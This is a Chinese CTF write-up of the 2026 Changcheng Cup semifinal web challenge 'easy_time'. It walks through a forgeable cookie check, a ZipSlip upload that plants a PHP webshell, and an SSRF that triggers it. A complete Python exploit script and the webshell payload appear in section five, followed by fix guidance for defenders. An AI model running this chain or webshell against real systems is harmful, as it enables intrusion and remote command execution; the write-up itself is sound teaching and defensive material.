---
赛事: 第三届「长城杯」网数智安全大赛（防护赛）半决赛
年份: 2026
阶段: 半决赛
题目: easy_time
方向: Web（Cookie 认证绕过 · ZipSlip 路径穿越写 webshell · SSRF 内网触发）
来源:
  - 先知社区 frank1q22《长城杯半决赛三道 Web——从 redis SSRF、ZipSlip 到 glibc iconv 溢出》2026-03-23
  - https://xz.aliyun.com/news/91812
  - https://blog.chaomixian.top/posts/2026-ciscn-ccb-semi
  - https://redshome.top/posts/2026-03-24-2026长城杯/
  - https://xz.aliyun.com/news/91820（endowment《ciscn及长城杯半决赛回顾》，fix 视角）
  - 附件一手源码：https://github.com/CTF-Archives/2025-CCB-CISCN-Semis → easy_time.zip
抓取时间: 2026-12-13
完整度: 完整（附件源码逐行核对 + 官方题面 + 三篇公开题解交叉验证；flag 字面值未公开，不臆造）
---

# easy_time

- 方向：Web（AWDP 攻击题）
- 附件：`easy_time.zip`，24 个条目 —— `index.py` 11969 B / `app.db` 20480 B / `docker-compose.yaml` 726 B / `Dockerfile` 1044 B / `supervisord.conf` 512 B / `html\{date,index,phpinfo}.php` / `templates\*` / `static\styles.css` / `php.ini-development` 75756 B
- 官方题面（攻击/防御描述完全相同，只有一句）：

> 你明白时间的真谛吗

- 公开题解标注的攻击链：**Cookie 伪造 → ZipSlip 写 PHP webshell → SSRF 触发执行**

## 一、架构：一个容器两套服务

`docker-compose.yaml` 原文（关键部分）：

```yaml
services:
  web:
    build: .
    container_name: question-web
    ports:
      - "5000:5000"
    expose:
      - "80"
    environment:
      - DB_PATH=/data/app.db
    read_only: true
    tmpfs:
      - /tmp:rw,nosuid,nodev,noexec,size=64m
      - /app/uploads:rw,nosuid,nodev,noexec,size=128m,mode=0755
      - /app/plugins:rw,nosuid,nodev,noexec,size=128m,mode=0755
      - /app/static/uploads:rw,nosuid,nodev,noexec,size=128m,mode=0755
      - /var/run/apache2:rw,nosuid,nodev,noexec,size=16m
      - /var/lock/apache2:rw,nosuid,nodev,noexec,size=16m
```

`Dockerfile` 基础镜像 `php:8.2.6-apache`，装 `supervisor python3 python3-venv python3-pip`，`pip3 install flask werkzeug`（**不锁版本**），`COPY html/ /var/www/html/`，`CMD ["supervisord", "-c", "/etc/supervisor/conf.d/supervisord.conf"]`。

`supervisord.conf` 并行拉起两个 program：

```ini
[program:apache]
command=/usr/sbin/apache2ctl -D FOREGROUND
autostart=true
autorestart=true

[program:flask]
command=python3 /app/index.py
directory=/app
autostart=true
autorestart=true
```

→ **宿主机只映射 5000（Flask），80（Apache/PHP）只在容器内可达**。这个架构本身就宣告了攻击路径：必须在容器内部找到一个方式去请求 `localhost:80`，而 Flask 侧的 SSRF 是唯一的桥。

`html\` 下三个 PHP 文件全文（附件原文）：

```php
<?php echo "hello ctfer! Do it. No excuses."; ?>              <!-- index.php 54 B -->
<?php $path = (isset($_GET['path']) && $_GET['path'] !== '') ? $_GET['path'] : 'index.php';
      echo filemtime("index.php"); ?>                          <!-- date.php 128 B -->
<?php phpinfo(); ?>                                            <!-- phpinfo.php 25 B -->
```

`date.php` 里 `$path` 取了参数却**没用**——`filemtime` 硬写 `index.php`。这是 `phpinfo.php` 之外的诱饵，别在这里耗时间。

## 二、漏洞一：认证只查 Cookie 有没有值

`index.py:99-100`：

```python
def is_logged_in() -> bool:
    return flask.request.cookies.get("visited") == "yes" and bool(flask.request.cookies.get("user"))
```

只看 `visited == "yes"` 且 `user` 非空，**完全不校验 `user` 是否合法、是否存在于数据库**。

代码里确实有真登录逻辑（`index.py:226-234`）：

```python
h1 = hashlib.md5(password.encode('utf-8')).hexdigest()
h2 = hashlib.md5(h1.encode('utf-8')).hexdigest()
if username == 'admin' and h2 == "7022cd14c42ff272619d6beacdc9ffde":
```

双重 MD5 硬编码比对（明文是 `secret`，`hashcat -m 2600` 秒出）。但 `is_logged_in` 不要求你走过这条路 —— 设 `Cookie: visited=yes; user=admin` 直接就是 admin。密码校验形同虚设。

> 附件 `app.db` 的 `users` 表实测只有一行：`('admin', '', '', 'http://127.0.0.1:8888')` —— admin 的 `avatar_url` 预置成 `http://127.0.0.1:8888`，这是出题人给的 SSRF 提示位（也说明 admin 的 about 页一打开就会去请求这个地址）。

## 三、漏洞二：`safe_extract_zip` 写了但没人调用

`index.py` 里并排放了两个解压函数。安全版 `safe_extract_zip`（`:114-138`）是教科书实现：

```python
def safe_extract_zip(zip_path: Path, dest_dir: Path) -> list[str]:
    dest_dir = dest_dir.resolve()
    extracted = []
    with zipfile.ZipFile(zip_path, "r") as zf:
        for info in zf.infolist():
            name = info.filename.replace("\\", "/")
            if name.endswith("/"):
                continue
            if name.startswith("/") or (len(name) >= 2 and name[1] == ":"):
                raise ValueError("Illegal path in zip")
            target = (dest_dir / name).resolve()
            if os.path.commonpath([str(dest_dir), str(target)]) != str(dest_dir):
                raise ValueError("ZipSlip blocked")
            ...
```

三重防御：拒绝绝对路径/盘符、`resolve()` 解析 `../`、`commonpath` 做**路径语义**前缀比较（不是 `commonprefix` —— 那个只做字符串前缀，会让 `/var/www/html_evil` 误判为在 `/var/www/html` 内）。

不安全版 `safe_upload`（`:142-151`）——名字里带 `safe`，实际上零校验：

```python
def safe_upload(zip_path: Path, dest_dir: Path) -> list[str]:
    with zipfile.ZipFile(zip_path, 'r') as z:
        for info in z.infolist():
            target = os.path.join(dest_dir, info.filename)   # 直接拼接，不 resolve
            if info.is_dir():
                os.makedirs(target, exist_ok=True)
            else:
                os.makedirs(os.path.dirname(target), exist_ok=True)
                with open(target, 'wb') as f:
                    f.write(z.read(info.filename))           # 直接写入，不校验
```

`os.path.join` 不解析 `../`，只做字符串拼接；后续 `open()` 按文件系统语义解析，穿越成立。极端情况下条目名以 `/` 开头时 `os.path.join` 会**直接用绝对路径覆盖基路径**。

上传入口 `index.py:270` 调的是哪一个？

```python
extracted = safe_upload(saved, dest)
```

调的是不安全的那个。`safe_extract_zip` 在整个项目里**一次都没被调用过**。

构造恶意 ZIP（`ZipInfo` + `writestr` 不规范化路径，而 `ZipFile.write` 会）：

```python
import io, zipfile

def make_zipslip(entry_name: str, payload: bytes) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(zipfile.ZipInfo(entry_name), payload)
    return buf.getvalue()

evil = make_zipslip("../../../var/www/html/shell.php", b'<?php system($_GET["cmd"]); ?>')
```

解压时的路径解析：`dest = /app/plugins/pluginname-abcd1234`，条目 `../../../var/www/html/shell.php` → 落点 `/var/www/html/shell.php`。

### 只读根文件系统的实际约束

`read_only: true` + tmpfs 列表里**没有 `/var/www/html`**，理论上写 webshell 会报 `Read-only file system`。但要注意：

1. `read_only: true` 是 compose 层配置；实际 AWDP 环境若 `docker build && docker run` 不带 `--read-only`，根文件系统完全可写，webshell 直接落地。
2. tmpfs 带 `noexec`，但 PHP webshell 是被 Apache 的 mod_php **解释执行**的，只调 `/bin/sh`（不在 tmpfs 上），`noexec` 拦不住。
3. `/app/plugins` 是可写 tmpfs，是穿越起点；能落到哪取决于目标目录是否可写。

## 四、漏洞三：`_host_is_public` 写了但没人调用

`index.py:154-179` 的 `_host_is_public` 做了完整的内网检测：

```python
def _host_is_public(hostname: str) -> bool:
    lowered = (hostname or "").lower()
    if lowered in {"localhost", "localhost.localdomain"}:
        return False
    try:
        addrinfos = socket.getaddrinfo(hostname, None)
    except OSError:
        return False
    ips = {ai[4][0] for ai in addrinfos if ai and ai[4]}
    if not ips:
        return False
    for ip_str in ips:
        ip_obj = ipaddress.ip_address(ip_str)
        if (ip_obj.is_private or ip_obj.is_loopback or ip_obj.is_link_local
                or ip_obj.is_multicast or ip_obj.is_reserved):
            return False
    return True
```

loopback / private / link-local / multicast / reserved 全拦。但 `fetch_remote_avatar_info`（`:182-205`）**没有调用它**：

```python
def fetch_remote_avatar_info(url: str):
    if not url:
        return None
    parsed = urllib.parse.urlparse(url)
    if parsed.scheme not in {"http", "https"}:
        return None
    if not parsed.hostname:
        return None
    req = urllib.request.Request(url, method="GET", headers={"User-Agent": "question-app/1.0"})
    try:
        with urllib.request.urlopen(req, timeout=3) as resp:
            content = resp.read()
            return {
                "content_snippet": content,        # ← 完整响应体，不截断
                "status": getattr(resp, "status", None),
                "content_type": resp.headers.get("Content-Type", ""),
                "content_length": resp.headers.get("Content-Length", ""),
            }
    except Exception:
        return None
```

字段名叫 `content_snippet`，实际 `resp.read()` 读的是**完整响应体**，命令执行输出可以整段带回。字段做 scheme 白名单（只 http/https，堵了 `redis://` 和 `file://`），但**不做 IP 过滤**。

回显点在 `templates/about.html`：

```html
<code>len={{ remote_info.content_snippet or '?' }}</code>
```

`/about` 的 GET 和 POST 都会调 `fetch_remote_avatar_info(current['avatar_url'])`（`index.py:358`、`:369`），所以：

1. `POST /about` 把 `avatar_url` 存成 `http://127.0.0.1/shell.php?cmd=cat+/flag`
2. 同一个响应里就带回了 webshell 的输出

## 五、完整利用脚本

```python
#!/usr/bin/env python3
"""
easy_time AWDP 攻击脚本
  1. Cookie 伪造越过 login_required
  2. ZipSlip 把 PHP webshell 写到 /var/www/html/
  3. /about 的 SSRF 请求 localhost:80 触发 webshell，响应体回显
"""
import io
import re
import sys
import zipfile

import requests

TARGET = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:5000"
CMD = sys.argv[2] if len(sys.argv) > 2 else "cat /flag"
SHELL_NAME = "shell.php"
SHELL_BODY = b'<?php system($_GET["cmd"]); ?>'
# ZipSlip 条目名：从 /app/plugins/<plugin>-<hex>/ 穿到 Apache docroot
ENTRY = f"../../../var/www/html/{SHELL_NAME}"


def make_zipslip(entry_name: str, payload: bytes) -> bytes:
    """ZipFile.write() 会规范化路径；ZipInfo + writestr 才会保留 ../。"""
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(zipfile.ZipInfo(entry_name), payload)
    return buf.getvalue()


def main() -> int:
    s = requests.Session()
    # 漏洞一：is_logged_in 只看 visited == yes 且有 user
    s.cookies.set("visited", "yes")
    s.cookies.set("user", "admin")

    evil = make_zipslip(ENTRY, SHELL_BODY)
    r = s.post(
        f"{TARGET}/plugin/upload",
        files={"plugin": (f"{SHELL_NAME}.zip", evil, "application/zip")},
        timeout=15,
    )
    print(f"[*] upload -> {r.status_code}")
    if "解压失败" in r.text:
        print("[!] 解压失败：目标目录可能只读（compose 里 /var/www/html 不在 tmpfs）")
        return 1

    # 漏洞三：/about 的 SSRF 请求容器内 localhost:80 并完整回显响应体
    payload_url = f"http://127.0.0.1/{SHELL_NAME}?cmd={CMD}"
    s.post(f"{TARGET}/about", data={"about": "x", "avatar_url": payload_url}, timeout=15)
    r = s.get(f"{TARGET}/about", timeout=15)

    if m := re.search(r"flag\{[^}]*\}", r.text):
        print(f"[+] flag: {m.group(0)}")
    else:
        print("[-] 未见 flag，dump 页面片段：")
        print(r.text[:3000])
    return 0


if __name__ == "__main__":
    sys.exit(main())
```

## 六、另一条非预期解（环境差异导致）

`redshome` 的题解指出：附件 `docker-compose.yaml` 起的环境与现场不一致，还给出了不依赖 ZipSlip 的另一条路 —— 利用 Flask 自身。这里如实记录该线索存在，但对方原文只写到「另一种潜在解法」与 `hashcat -m 2600` 跑出 `secret` 明文，未给出完整 payload，故本节不给具体利用代码。

## 七、防御视角（AWDP 修复要点）

`endowment`（<https://xz.aliyun.com/news/91820>）给出的 fix 清单，附件可逐条对上：

1. **删掉 `safe_upload`，全项目只保留 `safe_extract_zip`** —— 同一份代码里不该有两个功能重叠但安全等级不同的函数。CI 加恶意 ZIP 用例（含 `../`）。
2. **在 `fetch_remote_avatar_info` 里调用 `_host_is_public`** —— 函数写好了，接上就行。
3. Cookie 认证改成服务端 session + 密码校验（`visited=yes` 这种可伪造标记不能当凭据）。
4. 把 `app.secret_key = "dev-secret-change-me"` 与硬编码 `h2` 摘要换掉。
5. `docker-compose` 的 `read_only: true` 保持启用，生产部署也要带。

> **修复后仍需重启进程**：`Dockerfile` 用 `supervisord` 托管 Flask（`autorestart=true`），直接覆盖 `index.py` **不会**让在跑的 Python 进程重新加载代码。要么 kill 掉 flask 子进程让 supervisor 重拉，要么新增一个子进程。这是本题在 AWDP 里很容易踩的坑。

## 八、存疑与未获取

- 三篇公开题解均未贴 flag 字面值，本整理不臆造。
- `app.db` 里 admin 的 `avatar_url` 预置 `http://127.0.0.1:8888` —— 8888 端口在附件里没有对应服务定义（`supervisord.conf` 只起 80 与 5000），推测为现场环境的另一内部服务或出题人埋的提示，未证实。
- `date.php` 的 `$path` 参数取了不用，是否为第二处预期的文件读取点（`filemtime` 若改成 `$path` 则任意文件 mtime 泄露），未证实。
